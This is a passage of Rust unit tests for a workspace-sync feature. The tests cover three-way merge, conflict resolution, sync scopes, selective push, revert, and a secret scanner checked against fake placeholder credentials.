        remote_host.remark = "Updated by teammate".into();
        let remote = extract_workspace_snapshot(&meta, &[remote_host], &ResourcesStoreData::default());

        let outcome = merge_3way(Some(&base), &local, &remote);
        assert!(outcome.conflicts.is_empty());
        assert!(outcome.summary.auto_merged >= 1);
        assert!(outcome.has_local_changes_to_push);
        let merged = outcome.merged.machines.get("custom:1").unwrap();
        assert_eq!(merged.tags, vec!["prod".to_string(), "web".to_string()]);
        assert_eq!(merged.remark, "Updated by teammate");
    }

    #[test]
    fn three_way_merge_detects_same_field_and_edit_delete_conflicts() {
        let meta = sample_meta("team-prod");
        let h1 = sample_host("custom:1", "team-prod");
        let h2 = sample_host("custom:2", "team-prod");
        let base = extract_workspace_snapshot(&meta, &[h1.clone(), h2.clone()], &ResourcesStoreData::default());

        let mut local_h1 = h1.clone();
        local_h1.hostname = "10.0.1.50".into();
        let mut local_h2 = h2.clone();
        local_h2.remark = "Kept locally".into();
        let local = extract_workspace_snapshot(&meta, &[local_h1, local_h2], &ResourcesStoreData::default());

        let mut remote_h1 = h1;
        remote_h1.hostname = "10.0.1.99".into();
        // h2 deleted on remote
        let remote = extract_workspace_snapshot(&meta, &[remote_h1], &ResourcesStoreData::default());

        let outcome = merge_3way(Some(&base), &local, &remote);
        assert_eq!(outcome.conflicts.len(), 2);
        let c_field = outcome
            .conflicts
            .iter()
            .find(|c| c.kind == SyncConflictKind::MachineField)
            .unwrap();
        assert_eq!(c_field.field.as_deref(), Some("hostname"));
        let c_del = outcome
            .conflicts
            .iter()
            .find(|c| c.kind == SyncConflictKind::MachineDelete)
            .unwrap();
        assert_eq!(c_del.entity_id, "custom:2");

        let resolved = apply_conflict_resolutions(
            Some(&base),
            &local,
            &remote,
            &[
                SyncConflictResolution {
                    conflict_id: c_field.id.clone(),
                    choice: SyncConflictResolutionChoice::KeepLocal,
                },
                SyncConflictResolution {
                    conflict_id: c_del.id.clone(),
                    choice: SyncConflictResolutionChoice::TakeRemote,
                },
            ],
        )
        .unwrap();
        assert!(resolved.conflicts.is_empty());
        assert_eq!(
            resolved.merged.machines.get("custom:1").unwrap().hostname,
            "10.0.1.50"
        );
        assert!(!resolved.merged.machines.contains_key("custom:2"));
    }

    #[test]
    fn topology_sync_round_trip_legacy_and_extended_and_secret_scan() {
        use crate::resources::{TopologyEdge, TopologyMetadataValue, TopologyNode};

        let meta = sample_meta("team-topo");
        let mut res = ResourcesStoreData::default();
        let mut metadata = std::collections::BTreeMap::new();
        metadata.insert("image".into(), TopologyMetadataValue::Single("nginx:1.25".into()));
        metadata.insert(
            "evidence".into(),
            TopologyMetadataValue::List(vec!["nginx:api.example.com".into()]),
        );
        res.topologies.push(TopologyDiagram {
            id: "topo:ext".into(),
            name: "Extended".into(),
            category: Some("RR88".into()),
            note: Some("Architecture notes".into()),
            tags: Some(vec!["prod".into()]),
            groups: vec![TopologyGroup {
                id: "g1".into(),
                title: "VPS-1".into(),
                subtitle: Some("8vCPU · 16GB".into()),
                host_id: Some("custom:1".into()),
                kind: Some("vps".into()),
                border_style: Some("solid".into()),
                note: Some("Cluster note".into()),
                color: "#38bdf8".into(),
                x: 0.0,
                y: 0.0,
                width: 400.0,
                height: 300.0,
            }],
            nodes: vec![TopologyNode {
                id: "n1".into(),
                kind: "process".into(),
                label: "api".into(),
                runtime: Some("docker".into()),
                role: Some("be".into()),
                env: Some("prod".into()),
                ports: Some(vec![8080]),
                domains: Some(vec!["api.example.com".into()]),
                note: Some("API note".into()),
                metadata: Some(metadata),
                group_id: Some("g1".into()),
                ..Default::default()
            }],
            edges: vec![TopologyEdge {
                id: "e1".into(),
                source_node_id: "n1".into(),
                target_node_id: "n2".into(),
                label: "https".into(),
                direction: "forward".into(),
                style: "solid".into(),
                color: "#38bdf8".into(),
                routing: "curved".into(),
                protocol: Some("https".into()),
                port: Some(443),
                note: Some("TLS".into()),
                evidence: Some(vec!["ss:est".into()]),
                ..Default::default()
            }],
            show_auto_routes: true,
            workspace_id: "team-topo".into(),
            ..Default::default()
        });

        let snap = extract_workspace_snapshot(&meta, &[], &res);
        let mut files = snapshot_to_files(&snap).unwrap();
        // Inject a legacy topology file without any new optional fields.
        files.insert(
            "topologies/topo__legacy.json".into(),
            r#"{"id":"topo:legacy","name":"Legacy","description":"","nodes":[],"groups":[],"edges":[],"showAutoRoutes":true,"createdDate":1,"updatedDate":1,"workspaceId":"team-topo"}"#.into(),
        );

        let parsed = files_to_snapshot(&files, &meta).unwrap();
        assert!(parsed.topologies.contains_key("topo:legacy"));
        let ext = parsed.topologies.get("topo:ext").unwrap();
        assert_eq!(ext.category.as_deref(), Some("RR88"));
        assert_eq!(ext.nodes[0].runtime.as_deref(), Some("docker"));
        assert_eq!(ext.edges[0].port, Some(443));

        // Secret guard catches secrets accidentally written into topology note/metadata.
        let mut secret_files = BTreeMap::new();
        secret_files.insert(
            "topologies/topo__leak.json".into(),
            r#"{"id":"topo:leak","note":"password=SuperSecret1234"}"#.into(),
        );
        let findings = scan_files_for_secrets(&secret_files, &[]);
        assert!(!findings.is_empty(), "expected secret guard to flag topology note");
    }

    #[test]
    fn three_way_merge_keep_both_copy_clones_topology_snippet_layout() {
        let meta = sample_meta("team-prod");
        let mut base_res = ResourcesStoreData::default();
        base_res.snippets.push(SnippetItem {
            id: "snip:1".into(),
            name: "Check".into(),
            remark: String::new(),
            code: "echo base".into(),
            package_id: None,
            created_date: 1,
            workspace_id: "team-prod".into(),
        });
        let base = extract_workspace_snapshot(&meta, &[], &base_res);

        let mut local_res = base_res.clone();
        local_res.snippets[0].code = "echo local".into();
        let local = extract_workspace_snapshot(&meta, &[], &local_res);

        let mut remote_res = base_res;
        remote_res.snippets[0].code = "echo remote".into();
        let remote = extract_workspace_snapshot(&meta, &[], &remote_res);

        let outcome = merge_3way(Some(&base), &local, &remote);
        assert_eq!(outcome.conflicts.len(), 1);
        assert!(outcome.conflicts[0].allow_keep_both_copy);

        let resolved = apply_conflict_resolutions(
            Some(&base),
            &local,
            &remote,
            &[SyncConflictResolution {
                conflict_id: outcome.conflicts[0].id.clone(),
                choice: SyncConflictResolutionChoice::KeepBothCopy,
            }],
        )
        .unwrap();
        assert!(resolved.conflicts.is_empty());
        assert_eq!(resolved.merged.snippets.len(), 2);
        assert_eq!(resolved.merged.snippets.get("snip:1").unwrap().code, "echo remote");
        assert!(resolved
            .merged
            .snippets
            .values()
            .any(|s| s.id != "snip:1" && s.code == "echo local"));
    }

    #[test]
    fn three_way_merge_workspace_manifest_collections_by_id() {
        let meta = sample_meta("team-prod");
        let mut base_res = ResourcesStoreData::default();
        base_res.groups.push(MachineGroup {
            id: "grp:1".into(),
            name: "Prod".into(),
            remark: String::new(),
            created_date: 1,
            workspace_id: "team-prod".into(),
        });
        let base = extract_workspace_snapshot(&meta, &[], &base_res);

        let mut local_res = base_res.clone();
        local_res.groups.push(MachineGroup {
            id: "grp:local".into(),
            name: "LocalOnly".into(),
            remark: String::new(),
            created_date: 2,
            workspace_id: "team-prod".into(),
        });
        let local = extract_workspace_snapshot(&meta, &[], &local_res);

        let mut remote_res = base_res;
        remote_res.groups.push(MachineGroup {
            id: "grp:remote".into(),
            name: "RemoteAdded".into(),
            remark: String::new(),
            created_date: 2,
            workspace_id: "team-prod".into(),
        });
        let remote = extract_workspace_snapshot(&meta, &[], &remote_res);

        let outcome = merge_3way(Some(&base), &local, &remote);
        assert!(outcome.conflicts.is_empty());
        assert_eq!(outcome.merged.manifest.groups.len(), 3);
    }

    #[test]
    fn secret_guard_catches_all_patterns_and_respects_overrides() {
        let mut files = BTreeMap::new();
        files.insert(
            "machines/custom__1.md".into(),
            [
                "-----BEGIN OPENSSH PRIVATE KEY-----",
                "ghp_1234567890abcdefghij123456",
                "github_pat_1234567890_abcdefghij12345678",
                "glpat-1234567890abcdefghij",
                "AKIAIOSFODNN7EXAMPLE",
                "sk-1234567890abcdefghijkl",
                "password=supersecretvalue",
                "api_key: \"abcd123456\"",
            ]
            .join("\n"),
        );
        // Normal canonical JSON must NOT trigger false positives
        files.insert(
            "machines/custom__2.json".into(),
            "{\n  \"alias\": \"web-1\",\n  \"hostname\": \"10.0.0.1\",\n  \"id\": \"custom:2\"\n}\n".into(),
        );

        let findings = scan_files_for_secrets(&files, &[]);
        let rules: BTreeSet<&str> = findings.iter().map(|f| f.rule_id.as_str()).collect();
        assert!(rules.contains("private_key_pem"), "missing pem: {rules:?}");
        assert!(rules.contains("github_pat"), "missing github pat: {rules:?}");
        assert!(rules.contains("gitlab_pat"), "missing gitlab pat: {rules:?}");
        assert!(rules.contains("aws_access_key"), "missing aws key: {rules:?}");
        assert!(rules.contains("sk_api_key"), "missing sk key: {rules:?}");
        assert!(rules.contains("kv_secret"), "missing kv secret: {rules:?}");
        for f in &findings {
            assert!(!f.masked_preview.contains("supersecretvalue"));
            assert!(!f.masked_preview.contains("1234567890abcdefghij123456"));
            assert_eq!(f.file, "machines/custom__1.md");
        }

        let first_id = findings[0].id.clone();
        let filtered = scan_files_for_secrets(&files, &[first_id.clone()]);
        assert_eq!(filtered.len(), findings.len() - 1);
        assert!(filtered.iter().all(|f| f.id != first_id));
    }

    #[test]
    fn compute_workspace_sync_status_ignores_local_only_edits_and_counts_shared_diffs() {
        let meta = sample_meta("team-prod");
        let h1 = sample_host("custom:1", "team-prod");
        let base =
            extract_workspace_snapshot(&meta, &[h1.clone()], &ResourcesStoreData::default());

        let clean = compute_workspace_sync_status(
            &meta,
            &[h1.clone()],
            &ResourcesStoreData::default(),
            Some(&base),
        )
        .unwrap();
        assert_eq!(clean.pending_changes, 0);

        // Changing ONLY local-only fields must NOT mark workspace as dirty
        let mut local_only_edited = h1.clone();
        local_only_edited.user = "other-local-user".into();
        local_only_edited.startup_command = "ls -la".into();
        local_only_edited.show_status = true;
        let still_clean = compute_workspace_sync_status(
            &meta,
            &[local_only_edited],
            &ResourcesStoreData::default(),
            Some(&base),
        )
        .unwrap();
        assert_eq!(still_clean.pending_changes, 0);
        assert_eq!(still_clean.local_hash, clean.local_hash);

        // Changing shared fields MUST count pending changes and change hash
        let mut shared_edited = h1;
        shared_edited.remark = "Updated remark".into();
        shared_edited.note = "New note content".into();
        let dirty = compute_workspace_sync_status(
            &meta,
            &[shared_edited.clone()],
            &ResourcesStoreData::default(),
            Some(&base),
        )
        .unwrap();
        assert_eq!(dirty.pending_changes, 2); // machine json + machine md
        assert_ne!(dirty.local_hash, clean.local_hash);

        // Updating base clears pending count
        let next_base =
            extract_workspace_snapshot(&meta, &[shared_edited.clone()], &ResourcesStoreData::default());
        let after_sync = compute_workspace_sync_status(
            &meta,
            &[shared_edited],
            &ResourcesStoreData::default(),
            Some(&next_base),
        )
        .unwrap();
        assert_eq!(after_sync.pending_changes, 0);
    }

    #[test]
    fn topology_updated_date_and_manifest_label_do_not_cause_phantom_diffs() {
        let mut meta = sample_meta("team-prod");
        let mut res = ResourcesStoreData::default();
        res.topologies.push(TopologyDiagram {
            id: "topo:1".into(),
            name: "Main".into(),
            updated_date: 100,
            workspace_id: "team-prod".into(),
            ..Default::default()
        });
        let base = extract_workspace_snapshot(&meta, &[], &res);

        // Bump updated_date only + rename local workspace metadata
        res.topologies[0].updated_date = 9999;
        meta.name = "Local Alias".into();
        meta.remark = "Local remark".into();

        let status = compute_workspace_sync_status(&meta, &[], &res, Some(&base)).unwrap();
        assert_eq!(status.pending_changes, 0);
        assert!(status.changes.is_empty());

        let base_status =
            compute_workspace_sync_status(&sample_meta("team-prod"), &[], &{
                let mut r = res.clone();
                r.topologies[0].updated_date = 100;
                r
            }, Some(&base))
            .unwrap();
        assert_eq!(status.local_hash, base_status.local_hash);
    }

    #[test]
    fn sync_scopes_filter_status_remote_merge_and_local_apply() {
        let mut meta = sample_meta("team-prod");
        meta.sync = crate::workspace_store::WorkspaceSyncConfig::SharedFolder(
            crate::workspace_store::FolderSyncConfig {
                folder_path: "/tmp/sf".into(),
                read_only: false,
                auto_sync_on_launch: true,
                auto_sync_on_change: false,
                auto_sync_delay_secs: 30,
                sync_scopes: SyncScopeConfig {
                    topologies: false,
                    ..Default::default()
                },
            },
        );
        let h1 = sample_host("custom:1", "team-prod");
        let mut base_res = ResourcesStoreData::default();
        base_res.topologies.push(TopologyDiagram {
            id: "topo:base".into(),
            name: "Base Topo".into(),
            workspace_id: "team-prod".into(),
            ..Default::default()
        });
        let base = extract_workspace_snapshot(&meta, &[h1.clone()], &base_res);

        let mut local_res = base_res.clone();
        local_res.topologies[0].name = "Local Draft Topo".into();
        let local = extract_workspace_snapshot(&meta, &[h1.clone()], &local_res);

        // Disabled scope must not show up in pending changes
        let status = compute_workspace_sync_status(&meta, &[h1.clone()], &local_res, Some(&base)).unwrap();
        assert_eq!(status.pending_changes, 0);

        let mut remote_res = base_res;
        remote_res.topologies[0].name = "Team Remote Topo".into();
        let remote = extract_workspace_snapshot(&meta, &[h1.clone()], &remote_res);

        let sel = merge_3way_selective(
            Some(&base),
            &local,
            &remote,
            &meta.sync.effective_scopes(),
            false,
            None,
            &BTreeMap::new(),
        );
        assert!(sel.conflicts.is_empty());
        assert_eq!(sel.remote_merged.topologies["topo:base"].name, "Team Remote Topo");
        assert_eq!(sel.local_next.topologies["topo:base"].name, "Local Draft Topo");

        let mut hosts = vec![h1];
        let mut bindings = WorkspaceBindingsStore::default();
        apply_workspace_snapshot_scoped(
            "team-prod",
            &sel.local_next,
            &meta.sync.effective_scopes(),
            &mut hosts,
            &mut local_res,
            &mut bindings,
            1000,
        );
        assert_eq!(local_res.topologies[0].name, "Local Draft Topo");
    }

    #[test]
    fn selective_push_holds_unselected_edits_and_preserves_future_conflict_detection() {
        let meta = sample_meta("team-prod");
        let h1 = sample_host("custom:1", "team-prod");
        let mut h2 = sample_host("custom:2", "team-prod");
        h2.alias = "api-2".into();
        let base = extract_workspace_snapshot(
            &meta,
            &[h1.clone(), h2.clone()],
            &ResourcesStoreData::default(),
        );

        let mut local_h1 = h1.clone();
        local_h1.remark = "local h1".into();
        let mut local_h2 = h2.clone();
        local_h2.remark = "local h2".into();
        let local = extract_workspace_snapshot(
            &meta,
            &[local_h1.clone(), local_h2.clone()],
            &ResourcesStoreData::default(),
        );

        // Remote also changed h2!
        let mut remote_h2 = h2.clone();
        remote_h2.remark = "remote h2".into();
        let remote = extract_workspace_snapshot(
            &meta,
            &[h1, remote_h2],
            &ResourcesStoreData::default(),
        );

        let mut selected = BTreeSet::new();
        selected.insert("machine:custom:1".to_string());

        let first = merge_3way_selective(
            Some(&base),
            &local,
            &remote,
            &SyncScopeConfig::default(),
            false,
            Some(&selected),
            &BTreeMap::new(),
        );
        assert!(first.conflicts.is_empty());
        assert!(first.has_local_changes_to_push);
        assert_eq!(first.remote_merged.machines["custom:1"].remark, "local h1");
        assert_eq!(first.remote_merged.machines["custom:2"].remark, "remote h2");
        assert_eq!(first.local_next.machines["custom:2"].remark, "local h2");
        assert_eq!(first.base_next.machines["custom:2"].remark, "Primary API");
        assert!(first.warnings.iter().any(|w| w.contains("api-2")));

        // On next sync when user selects h2, base still holds "" so conflict MUST be detected!
        let second = merge_3way_selective(
            Some(&first.base_next),
            &first.local_next,
            &first.remote_merged,
            &SyncScopeConfig::default(),
            false,
            None,
            &BTreeMap::new(),
        );
        assert_eq!(second.conflicts.len(), 1);
        assert_eq!(second.conflicts[0].entity_id, "custom:2");
    }

    #[test]
    fn pull_only_pulls_remote_without_pushing_local_edits() {
        let meta = sample_meta("team-prod");
        let h1 = sample_host("custom:1", "team-prod");
        let base = extract_workspace_snapshot(&meta, &[h1.clone()], &ResourcesStoreData::default());

        let mut local_h1 = h1.clone();
        local_h1.remark = "local edit".into();
        let local = extract_workspace_snapshot(&meta, &[local_h1], &ResourcesStoreData::default());

        let h2 = sample_host("custom:2", "team-prod");
        let remote = extract_workspace_snapshot(&meta, &[h1, h2], &ResourcesStoreData::default());

        let outcome = merge_3way_selective(
            Some(&base),
            &local,
            &remote,
            &SyncScopeConfig::default(),
            true,
            None,
            &BTreeMap::new(),
        );
        assert!(!outcome.has_local_changes_to_push);
        assert!(outcome.conflicts.is_empty());
        assert!(outcome.local_next.machines.contains_key("custom:2"));
        assert_eq!(outcome.local_next.machines["custom:1"].remark, "local edit");
        assert_eq!(outcome.base_next.machines["custom:1"].remark, "Primary API");
    }

    #[test]
    fn revert_changes_from_base_restores_targeted_entities_independently() {
        let meta = sample_meta("team-prod");
        let mut h1 = sample_host("custom:1", "team-prod");
        h1.note = "base note".into();
        let mut base_res = ResourcesStoreData::default();
        base_res.topologies.push(TopologyDiagram {
            id: "topo:1".into(),
            name: "Base Topo".into(),
            workspace_id: "team-prod".into(),
            ..Default::default()
        });
        let base = extract_workspace_snapshot(&meta, &[h1.clone()], &base_res);

        // Local edits: machine remark + note, delete topo:1, add snip:new
        let mut hosts = vec![h1];
        hosts[0].remark = "dirty remark".into();
        hosts[0].note = "dirty note".into();
        let mut res = ResourcesStoreData::default();
        res.snippets.push(SnippetItem {
            id: "snip:new".into(),
            name: "Temp".into(),
            remark: String::new(),
            code: "ls".into(),
            package_id: None,
            created_date: 1,
            workspace_id: "team-prod".into(),
        });

        // Revert machine only -> note stays dirty
        revert_changes_from_base("team-prod", &base, &["machine:custom:1".into()], &mut hosts, &mut res);
        assert_eq!(hosts[0].remark, "Primary API");
        assert_eq!(hosts[0].note, "dirty note");

        // Revert note, restore deleted topology, delete added snippet
        revert_changes_from_base(
            "team-prod",
            &base,
            &["note:custom:1".into(), "topology:topo:1".into(), "snippet:snip:new".into()],
            &mut hosts,
            &mut res,
        );
        assert_eq!(hosts[0].note, "base note\n");
        assert_eq!(res.topologies.len(), 1);
        assert_eq!(res.topologies[0].id, "topo:1");
        assert!(res.snippets.is_empty());
    }
}
